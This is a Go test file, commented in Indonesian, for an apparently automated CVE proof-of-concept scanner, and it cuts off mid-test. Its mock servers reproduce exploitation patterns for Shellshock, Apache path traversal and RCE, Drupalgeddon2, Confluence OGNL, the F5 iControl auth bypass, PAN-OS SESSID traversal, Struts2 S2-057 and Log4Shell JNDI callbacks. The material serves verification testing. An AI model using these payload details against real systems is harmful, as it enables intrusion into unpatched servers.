package tools

// Test cve_poc (T7): fixture adalah server rentan mini per check CVE —
// Shellshock (UA dievaluasi), Apache traversal + mod_cgi, Drupalgeddon2
// (POST #post_render), Confluence (OGNL → header X-Cmd-Response), F5
// iControl util/bash (bypass header Connection + Basic admin: → JSON
// commandResult), PAN-OS hipreport (stateful: 404 → tulis via SESSID
// traversal → 403), Struts2 S2-057 (namespace OGNL per keluarga payload),
// Confluence text-inline.vm (label breakout + Execute() → header), dan
// Log4Shell (JNDI di UA/param → fixture MENDIAL listener tool sendiri,
// menirukan app rentan yang resolve JNDI). Negatif kunci: baseline yang
// sudah memuat signature (root:), echo payload mentah, server bersih,
// check tanpa callback (OOB skip jujur), dan PAN-OS yang menerima POST
// tapi TIDAK menulis file.
//
// Yang dikunci: konfirmasi in-band + verifikasi kedua, konfirmasi flow
// multi-langkah (PAN-OS tulis-baca, S2-057 dua keluarga), OOB via listener
// dengan remote addr tercatat, baseline gate, determinisme 12 run, cap >=
// pass penuh, validasi cves, alias 42013, dan IPv6.

import (
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"agent1337/internal/registry"
)

// cveTestIDOutput output `id` yang dikenali cmdHasIDOutput.
const cveTestIDOutput = "uid=33(www-data) gid=33(www-data) groups=33(www-data)"

// cveTestPasswd isi /etc/passwd mini.
const cveTestPasswd = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin"

// cveTestShellshockServer: User-Agent dieksekusi shell.
func cveTestShellshockServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		ua := r.Header.Get("User-Agent")
		if strings.HasPrefix(ua, "() { :; }; ") {
			script := strings.TrimPrefix(ua, "() { :; }; ")
			var out strings.Builder
			for _, cmd := range strings.Split(script, ";") {
				cmd = strings.TrimSpace(cmd)
				switch {
				case strings.HasPrefix(cmd, "echo "):
					out.WriteString(strings.TrimPrefix(cmd, "echo "))
				case cmd == "id":
					out.WriteString(cveTestIDOutput)
				}
			}
			fmt.Fprint(w, "home page "+out.String())
			return
		}
		fmt.Fprint(w, "home page")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestApacheServer: traversal .%2e/ membaca passwd + mod_cgi /bin/sh.
func cveTestApacheServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		p := r.URL.Path
		// Traversal (path sudah di-unescape oleh net/http).
		if strings.Contains(p, "/cgi-bin/") && strings.HasSuffix(p, "/etc/passwd") {
			fmt.Fprint(w, cveTestPasswd)
			return
		}
		if strings.HasSuffix(p, "/bin/sh") && r.Method == "POST" {
			b, _ := readAll(r)
			if strings.Contains(b, "echo Content-Type") {
				var out strings.Builder
				for _, cmd := range strings.Split(b, ";") {
					cmd = strings.TrimSpace(cmd)
					switch {
					case strings.HasPrefix(cmd, "echo "):
						out.WriteString(strings.TrimPrefix(cmd, "echo "))
					case cmd == "id":
						out.WriteString(cveTestIDOutput)
					}
				}
				fmt.Fprint(w, out.String())
				return
			}
		}
		fmt.Fprint(w, "apache default page")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestDrupalServer: POST #post_render dieksekusi.
func cveTestDrupalServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/user/register", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != "POST" {
			fmt.Fprint(w, "register form")
			return
		}
		b, _ := readAll(r)
		vals, err := url.ParseQuery(b)
		if err != nil || vals.Get("form_id") != "user_register_form" {
			fmt.Fprint(w, "register form")
			return
		}
		if _, ok := vals["mail[#post_render][]"]; ok {
			markup := vals.Get("mail[#markup]")
			var out strings.Builder
			for _, cmd := range strings.Split(markup, ";") {
				cmd = strings.TrimSpace(cmd)
				switch {
				case strings.HasPrefix(cmd, "echo "):
					out.WriteString(strings.TrimPrefix(cmd, "echo "))
				case cmd == "id":
					out.WriteString(cveTestIDOutput)
				}
			}
			fmt.Fprint(w, `[{"command":"insert","data":"`+out.String()+`"}]`)
			return
		}
		fmt.Fprint(w, "register form")
	})
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "drupal home")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestConfluenceServer: OGNL di path → eksekusi id → set header
// X-Cmd-Response.
func cveTestConfluenceServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		// net/http sudah men-decode path: ${(#a=...exec('id')...setHeader('X-Cmd-Response','<canary>'+...))}/
		raw := r.URL.Path
		if strings.Contains(raw, "getRuntime().exec('id')") && strings.Contains(raw, "setHeader('X-Cmd-Response'") {
			i := strings.Index(raw, "setHeader('X-Cmd-Response','")
			rest := raw[i+len("setHeader('X-Cmd-Response','"):]
			if j := strings.Index(rest, "'"); j >= 0 {
				canary := rest[:j]
				w.Header().Set("X-Cmd-Response", canary+cveTestIDOutput)
				fmt.Fprint(w, "confluence page")
				return
			}
		}
		fmt.Fprint(w, "confluence page")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestLog4ShellServer: bila melihat ${jndi:ldap://host:port/canary}
// (di UA atau query), MENDIAL alamat itu dan mengirim byte LDAP bind
// yang memuat canary — menirukan app rentan yang resolve JNDI.
func cveTestLog4ShellServer(t *testing.T) *httptest.Server {
	t.Helper()
	dial := func(v string) {
		i := strings.Index(v, "${jndi:ldap://")
		if i < 0 {
			return
		}
		rest := v[i+len("${jndi:ldap://"):]
		j := strings.Index(rest, "}")
		if j < 0 {
			return
		}
		addr, canary, ok := strings.Cut(rest[:j], "/")
		if !ok || addr == "" {
			return
		}
		conn, err := net.DialTimeout("tcp", addr, time.Second)
		if err != nil {
			return
		}
		defer conn.Close()
		// Byte pertama menirukan LDAP BindRequest yang memuat DN=canary.
		_, _ = conn.Write([]byte("\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00cn=" + canary))
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		dial(r.Header.Get("User-Agent"))
		dial(r.URL.Query().Get("q"))
		fmt.Fprint(w, "logging done")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestBaselineGatedServer: halaman yang memang memuat root: (mis.
// dokumentasi) — check traversal harus di-skip, bukan lolos.
func cveTestBaselineGatedServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "docs: example /etc/passwd root:x:0:0:root:/root:/bin/bash")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestEchoServer: meng-echo seluruh header/body — payload mentah
// terlihat → semua check harus ditolak.
func cveTestEchoServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		b, _ := readAll(r)
		fmt.Fprintf(w, "echo: ua=%s ct=%s body=%s", r.Header.Get("User-Agent"), r.Header.Get("Content-Type"), b)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestCleanServer: halaman statis.
func cveTestCleanServer(t *testing.T) *httptest.Server {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "welcome")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestF5Server: menirukan iControl REST yang rentan CVE-2022-1388 —
// hanya membalas commandResult bila trik bypass lengkap (Connection
// menyelundupkan token + Basic admin:), lalu mengeksekusi utilCmdArgs.
// Payload yang ter-echo mentah (tanpa eval) TIDAK memuat commandResult.
func cveTestF5Server(t *testing.T) *httptest.Server {
	t.Helper()
	execRe := regexp.MustCompile(`-c 'echo (\S+); id'`)
	mux := http.NewServeMux()
	mux.HandleFunc("/mgmt/tm/util/bash", func(w http.ResponseWriter, r *http.Request) {
		conn := r.Header.Get("Connection")
		if r.Method != "POST" || !strings.Contains(conn, "X-F5-Auth-Token") ||
			r.Header.Get("X-F5-Auth-Token") != "a" || r.Header.Get("Authorization") != "Basic YWRtaW46" {
			w.WriteHeader(http.StatusUnauthorized)
			fmt.Fprint(w, `{"code":401,"message":"Authorization failed"}`)
			return
		}
		b, _ := readAll(r)
		var payload struct {
			Command     string `json:"command"`
			UtilCmdArgs string `json:"utilCmdArgs"`
		}
		if err := json.Unmarshal([]byte(b), &payload); err != nil || payload.Command != "run" {
			w.WriteHeader(http.StatusBadRequest)
			fmt.Fprint(w, `{"code":400,"message":"invalid input"}`)
			return
		}
		m := execRe.FindStringSubmatch(payload.UtilCmdArgs)
		if m == nil {
			// Eksekusi "gagal": balas commandResult kosong (echo polos tidak
			// pernah menghasilkan commandResult).
			fmt.Fprint(w, `{"kind":"tm:util:bash:runstate","commandResult":""}`)
			return
		}
		fmt.Fprint(w, `{"kind":"tm:util:bash:runstate","command":"run","utilCmdArgs":"`+
			strings.ReplaceAll(payload.UtilCmdArgs, `"`, `\"`)+
			`","commandResult":"`+m[1]+" "+cveTestIDOutput+`"}`)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestPanOSServer: stateful — file canary awalnya 404; POST
// hipreport.esp dengan Cookie SESSID traversal MENULIS file ke webroot
// (menirukan bug path traversal CVE-2024-3400) → GET ulang 403.
func cveTestPanOSServer(t *testing.T) *httptest.Server {
	t.Helper()
	var mu sync.Mutex
	written := map[string]bool{}
	mux := http.NewServeMux()
	mux.HandleFunc("/global-protect/portal/images/", func(w http.ResponseWriter, r *http.Request) {
		name := strings.TrimPrefix(r.URL.Path, "/global-protect/portal/images/")
		mu.Lock()
		ok := written[name]
		mu.Unlock()
		if !ok {
			http.NotFound(w, r)
			return
		}
		w.WriteHeader(http.StatusForbidden)
		fmt.Fprint(w, "403 Forbidden")
	})
	mux.HandleFunc("/ssl-vpn/hipreport.esp", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != "POST" {
			http.NotFound(w, r)
			return
		}
		c, err := r.Cookie("SESSID")
		if err != nil || !strings.Contains(c.Value, "/../../../var/appweb/sslvpndocs/global-protect/portal/images/") {
			fmt.Fprint(w, "invalid required input parameters")
			return
		}
		// Menirukan penulisan file di luar webroot: nama file dari SESSID.
		name := c.Value[strings.LastIndex(c.Value, "/")+1:]
		mu.Lock()
		written[name] = true
		mu.Unlock()
		fmt.Fprint(w, "invalid required input parameters")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTestS2057Server: namespace OGNL dievaluasi — hanya keluarga payload
// yang "dikenali" fixture (regex ProcessBuilder→IOUtils/Writer) yang
// menghasilkan canary + id di body. Payload yang ter-echo mentah tidak
// lolos karena token (ProcessBuilder dst.) ikut ter-echo → ditolak gate.
func cveTestS2057Server(t *testing.T, family int) *httptest.Server {
	t.Helper()
	// Keluarga 1: allowStaticMethodAccess + IOUtils.copy; keluarga 2:
	// DEFAULT_MEMBER_ACCESS + getWriter. Canary diambil dari #cmd='echo <canary> $(id)'.
	cmdRe := regexp.MustCompile(`#cmd='echo (\S+) \$\(id\)'`)
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		p := r.URL.Path
		var wanted string
		switch family {
		case 1:
			wanted = "allowStaticMethodAccess"
		case 2:
			wanted = "DEFAULT_MEMBER_ACCESS"
		}
		if !strings.Contains(p, wanted) {
			fmt.Fprint(w, "struts showcase page")
			return
		}
		m := cmdRe.FindStringSubmatch(p)
		if m == nil {
			fmt.Fprint(w, "struts showcase page")
			return
		}
		fmt.Fprint(w, m[1]+" "+cveTestIDOutput)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// cveTest22527Server: menirukan text-inline.vm — label breakout
// dievaluasi: canary + output Execute({"id"}). Hanya varian label yang
// memuat findValue(#parameters.x/poc) yang "tembus"; halaman lain biasa.
func cveTest22527Server(t *testing.T) *httptest.Server {
	t.Helper()
	canaryRe := regexp.MustCompile(`'X-Cmd-Response','(\S+) '\+\(new freemarker\.template\.utility\.Execute\(\)\)\.exec\(\{"id"\}\)`)
	mux := http.NewServeMux()
	mux.HandleFunc("/template/aui/text-inline.vm", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != "POST" {
			fmt.Fprint(w, "text-inline")
			return
		}
		b, _ := readAll(r)
		vals, err := url.ParseQuery(b)
		if err != nil {
			fmt.Fprint(w, "text-inline")
			return
		}
		label := vals.Get("label")
		if !strings.Contains(label, ".KEY_velocity.struts2.context") || !strings.Contains(label, "findValue") {
			fmt.Fprint(w, "empty{name=}")
			return
		}
		poc := vals.Get("x")
		if poc == "" {
			poc = vals.Get("poc")
		}
		m := canaryRe.FindStringSubmatch(poc)
		if m == nil {
			fmt.Fprint(w, "empty{name=}")
			return
		}
		w.Header().Set("X-Cmd-Response", m[1]+" "+cveTestIDOutput)
		fmt.Fprint(w, "empty{name=}")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

// readAll membaca body request (test helper).
func readAll(r *http.Request) (string, error) {
	if r.Body == nil {
		return "", nil
	}
	b, err := io.ReadAll(io.LimitReader(r.Body, 1<<16))
	return string(b), err
}

func TestCVEPocShellshock(t *testing.T) {
	srv := cveTestShellshockServer(t)
	out, dir, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2014-6271",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "CVE-2014-6271") || !strings.Contains(joined, "technique=in_band") {
		t.Errorf("samples salah: %s", joined)
	}
	if _, err := os.Stat(filepath.Join(dir, "cve_poc.jsonl")); err != nil {
		t.Errorf("artifact cve_poc.jsonl tidak ada: %v", err)
	}
}

func TestCVEPocApacheTraversalAndRCE(t *testing.T) {
	srv := cveTestApacheServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2021-41773",
	})
	// Kedua check (traversal + rce) harus terkonfirmasi pada fixture ini.
	if out.Summary.Counters["confirmed"] != 2 {
		t.Fatalf("confirmed = %d, ingin 2 (traversal + rce; samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "apache-traversal") || !strings.Contains(joined, "apache-rce") {
		t.Errorf("samples tidak menyebut kedua check: %s", joined)
	}
}

func TestCVEPocApacheTraversalVerifyVariantRequired(t *testing.T) {
	// Server hanya merespons varian encoding pertama (.%2e/) — varian
	// verifikasi (.%2E/) gagal → traversal TIDAK boleh dilaporkan.
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		raw := r.URL.RawPath
		if raw == "" {
			raw = r.URL.EscapedPath()
		}
		if strings.Contains(raw, ".%2e/") && strings.HasSuffix(raw, "/etc/passwd") {
			fmt.Fprint(w, cveTestPasswd)
			return
		}
		fmt.Fprint(w, "apache default page")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)

	out, _, em := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2021-41773",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (verifikasi varian kedua gagal)", out.Summary.Counters["confirmed"])
	}
	if em.counter["unverified_hits"] < 1 {
		t.Errorf("unverified_hits = %d, ingin >= 1", em.counter["unverified_hits"])
	}
}

func TestCVEPocDrupalgeddon2(t *testing.T) {
	srv := cveTestDrupalServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2018-7600",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "CVE-2018-7600") {
		t.Errorf("samples salah: %s", joined)
	}
}

func TestCVEPocConfluenceHeaderMatcher(t *testing.T) {
	srv := cveTestConfluenceServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2022-26134",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
}

func TestCVEPocF5IControl(t *testing.T) {
	srv := cveTestF5Server(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2022-1388",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "CVE-2022-1388") || !strings.Contains(joined, "f5-icontrol") {
		t.Errorf("samples salah: %s", joined)
	}
}

func TestCVEPocF5RawEchoNoConfirm(t *testing.T) {
	// Server yang membalas commandResult berisi ECHO POLOS payload (tanpa
	// evaluasi): tidak ada output `id` → tidak boleh dikonfirmasi. Ini
	// penjaga arah echo untuk check F5 yang sengaja tidak memakai token
	// (respons sah juga memuat utilCmdArgs).
	mux := http.NewServeMux()
	mux.HandleFunc("/mgmt/tm/util/bash", func(w http.ResponseWriter, r *http.Request) {
		b, _ := readAll(r)
		// Echo polos payload (tanpa eval) — commandResult selalu kosong.
		fmt.Fprint(w, `{"commandResult":"`+strings.ReplaceAll(b, `"`, `\"`)+`"}`)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)

	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2022-1388",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (echo polos tanpa output id)", out.Summary.Counters["confirmed"])
	}
}

func TestCVEPocPanOSWriteReadFlow(t *testing.T) {
	srv := cveTestPanOSServer(t)
	out, _, em := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2024-3400",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "panos-hipreport") || !strings.Contains(joined, "technique=flow") {
		t.Errorf("samples salah: %s", joined)
	}
	// Bukti (di Extra — Detail terpotong 500 char) harus menyebut
	// 404 → ditulis → file ada.
	found := false
	for _, r := range em.rows {
		if r.State == "confirmed" && strings.Contains(r.Extra, "404") && strings.Contains(r.Extra, "ditulis") && strings.Contains(r.Extra, "file ada") {
			found = true
		}
	}
	if !found {
		t.Errorf("row confirmed tidak memuat bukti 404→tulis→ada (rows: %+v)", em.rows)
	}
}

func TestCVEPocPanOSNoWriteNoConfirm(t *testing.T) {
	// Server menerima POST hipreport (200) tapi TIDAK menulis file
	// (tidak rentan) → GET ulang tetap 404 → tidak konfirmasi.
	mux := http.NewServeMux()
	mux.HandleFunc("/global-protect/portal/images/", func(w http.ResponseWriter, r *http.Request) {
		http.NotFound(w, r)
	})
	mux.HandleFunc("/ssl-vpn/hipreport.esp", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "invalid required input parameters")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)

	out, _, em := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2024-3400",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (file tidak pernah ditulis)", out.Summary.Counters["confirmed"])
	}
	if em.counter["unverified_hits"] != 0 {
		t.Errorf("unverified_hits = %d, ingin 0 (tidak ada hit pertama)", em.counter["unverified_hits"])
	}
}

func TestCVEPocS2057Family1(t *testing.T) {
	srv := cveTestS2057Server(t, 1)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2018-11776",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "struts2-s2-057") {
		t.Errorf("samples salah: %s", joined)
	}
}

func TestCVEPocPanOSDeterministic(t *testing.T) {
	// Flow 3-langkah adalah logika baru yang paling stateful; kunci
	// determinisme: 12 run pada fixture yang sama → confirmed=1 tiap run
	// (canary acak per run, file menumpuk — tidak boleh saling ganggu).
	srv := cveTestPanOSServer(t)
	for i := 0; i < 12; i++ {
		out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
			"targets": []string{srv.URL + "/"},
			"cves":    "CVE-2024-3400",
		})
		if out.Summary.Counters["confirmed"] != 1 {
			t.Fatalf("run %d: confirmed = %d, ingin 1", i, out.Summary.Counters["confirmed"])
		}
	}
}

func TestCVEPocS2057Family2(t *testing.T) {
	// Fixture hanya mengenal keluarga 2 (DEFAULT_MEMBER_ACCESS) — flow
	// harus jatuh ke keluarga kedua setelah yang pertama gagal.
	srv := cveTestS2057Server(t, 2)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2018-11776",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (keluarga kedua; samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
}

func TestCVEPoc22527TextInline(t *testing.T) {
	srv := cveTest22527Server(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2023-22527",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "confluence-text-inline") {
		t.Errorf("samples salah: %s", joined)
	}
}

func TestCVEPocLog4ShellOOB(t *testing.T) {
	// Fixture mendial listener tool sendiri saat melihat JNDI → listener
	// mencatat koneksi ber-canary → konfirmasi OOB + remote addr.
	srv := cveTestLog4ShellServer(t)
	out, _, em := exploitRun(t, CVEPoc(), map[string]any{
		"targets":  []string{srv.URL + "/"},
		"cves":     "CVE-2021-44228",
		"callback": "127.0.0.1:0",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (samples: %v)", out.Summary.Counters["confirmed"], out.Summary.Samples)
	}
	joined := strings.Join(out.Summary.Samples, " | ")
	if !strings.Contains(joined, "CVE-2021-44228") || !strings.Contains(joined, "technique=oob") {
		t.Errorf("samples salah: %s", joined)
	}
	notes := strings.Join(out.Summary.Notes, " | ")
	if !strings.Contains(notes, "listener OOB aktif") {
		t.Errorf("notes tidak menyebut listener aktif: %s", notes)
	}
	// Row confirmed harus membawa remote_addr dari koneksi yang tercatat.
	found := false
	for _, r := range em.rows {
		if r.State == "confirmed" && strings.Contains(r.Extra, "remote_addr") && strings.Contains(r.Extra, "127.0.0.1:") {
			found = true
		}
	}
	if !found {
		t.Errorf("row confirmed tidak memuat remote_addr dari listener (rows: %+v)", em.rows)
	}
}

func TestCVEPocLog4ShellNoCallbackSkipped(t *testing.T) {
	srv := cveTestLog4ShellServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2021-44228",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (tanpa callback)", out.Summary.Counters["confirmed"])
	}
	if out.Summary.Counters["oob_skipped"] != 1 {
		t.Fatalf("oob_skipped = %d, ingin 1", out.Summary.Counters["oob_skipped"])
	}
	notes := strings.Join(out.Summary.Notes, " | ")
	if !strings.Contains(notes, "dilewati") {
		t.Errorf("notes tidak menyebut OOB dilewati: %s", notes)
	}
}

func TestCVEPocConnectOnlyNotConfirmed(t *testing.T) {
	// Port-scan style: fixture hanya CONNECT ke callback tanpa mengirim
	// canary → CanaryMatch=false → TIDAK boleh dikonfirmasi.
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		v := r.Header.Get("User-Agent") + " " + r.URL.Query().Get("q")
		if i := strings.Index(v, "${jndi:ldap://"); i >= 0 {
			rest := v[i+len("${jndi:ldap://"):]
			if j := strings.Index(rest, "}"); j >= 0 {
				addr, _, _ := strings.Cut(rest[:j], "/")
				conn, err := net.DialTimeout("tcp", addr, time.Second)
				if err == nil {
					_ = conn.Close() // connect-only, tanpa payload
				}
			}
		}
		fmt.Fprint(w, "logging done")
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)

	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets":  []string{srv.URL + "/"},
		"cves":     "CVE-2021-44228",
		"callback": "127.0.0.1:0",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (connect-only tanpa canary)", out.Summary.Counters["confirmed"])
	}
}

func TestCVEPocBaselineGate(t *testing.T) {
	// Baseline memuat root: → check traversal di-skip (baseline_gated),
	// bukan dilaporkan.
	srv := cveTestBaselineGatedServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2021-41773",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (root: ada di baseline)", out.Summary.Counters["confirmed"])
	}
	if out.Summary.Counters["baseline_gated"] < 1 {
		t.Errorf("baseline_gated = %d, ingin >= 1", out.Summary.Counters["baseline_gated"])
	}
}

func TestCVEPocEchoRejected(t *testing.T) {
	// Server meng-echo header/body mentah → token payload muncul → semua
	// check ditolak.
	srv := cveTestEchoServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets":  []string{srv.URL + "/"},
		"callback": "127.0.0.1:0",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (payload ter-echo)", out.Summary.Counters["confirmed"])
	}
}

func TestCVEPocCleanServerZero(t *testing.T) {
	srv := cveTestCleanServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets":  []string{srv.URL + "/"},
		"callback": "127.0.0.1:0",
	})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0", out.Summary.Counters["confirmed"])
	}
}

func TestCVEPocDeterministic(t *testing.T) {
	srv := cveTestShellshockServer(t)
	for i := 0; i < 12; i++ {
		out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
			"targets": []string{srv.URL + "/"},
			"cves":    "CVE-2014-6271",
		})
		if out.Summary.Counters["confirmed"] != 1 {
			t.Fatalf("run %d: confirmed = %d, ingin 1", i, out.Summary.Counters["confirmed"])
		}
	}
}

func TestCVEPocCapCoversFullPass(t *testing.T) {
	// Biaya pass penuh: baseline + 8 in-band × 2 + S2-057 flow (2 langkah)
	// × 2 + PAN-OS flow (3 langkah) × 2 + 2 vektor OOB.
	full := 1 + 8*2 + 2*2 + 3*2 + 2
	if full > cvePocMaxReqPerTarget {
		t.Fatalf("pass penuh %d > cap %d", full, cvePocMaxReqPerTarget)
	}
}

func TestCVEPocUnknownCVEListed(t *testing.T) {
	srv := cveTestCleanServer(t)
	_, err := CVEPoc().Run(testCtx(), registry.Input{
		Params: map[string]any{
			"targets": []string{srv.URL + "/"},
			"cves":    "CVE-9999-0001",
		},
	}, nopEmitter{})
	if err == nil || !strings.Contains(err.Error(), "tidak dikenal") || !strings.Contains(err.Error(), "CVE-2021-44228") {
		t.Fatalf("CVE tak dikenal → %v, ingin error 'tidak dikenal' + daftar korpus", err)
	}
}

func TestCVEPocAlias42013(t *testing.T) {
	// Alias CVE-2021-42013 dinormalisasi ke entri korpus 41773.
	srv := cveTestApacheServer(t)
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{srv.URL + "/"},
		"cves":    "CVE-2021-42013",
	})
	if out.Summary.Counters["confirmed"] != 2 {
		t.Fatalf("confirmed = %d, ingin 2 (alias → check 41773)", out.Summary.Counters["confirmed"])
	}
}

func TestCVEPocCallbackUnspecifiedRejected(t *testing.T) {
	srv := cveTestCleanServer(t)
	_, err := CVEPoc().Run(testCtx(), registry.Input{
		Params: map[string]any{
			"targets":  []string{srv.URL + "/"},
			"callback": "0.0.0.0:1389",
		},
	}, nopEmitter{})
	if err == nil || !strings.Contains(err.Error(), "unspecified") {
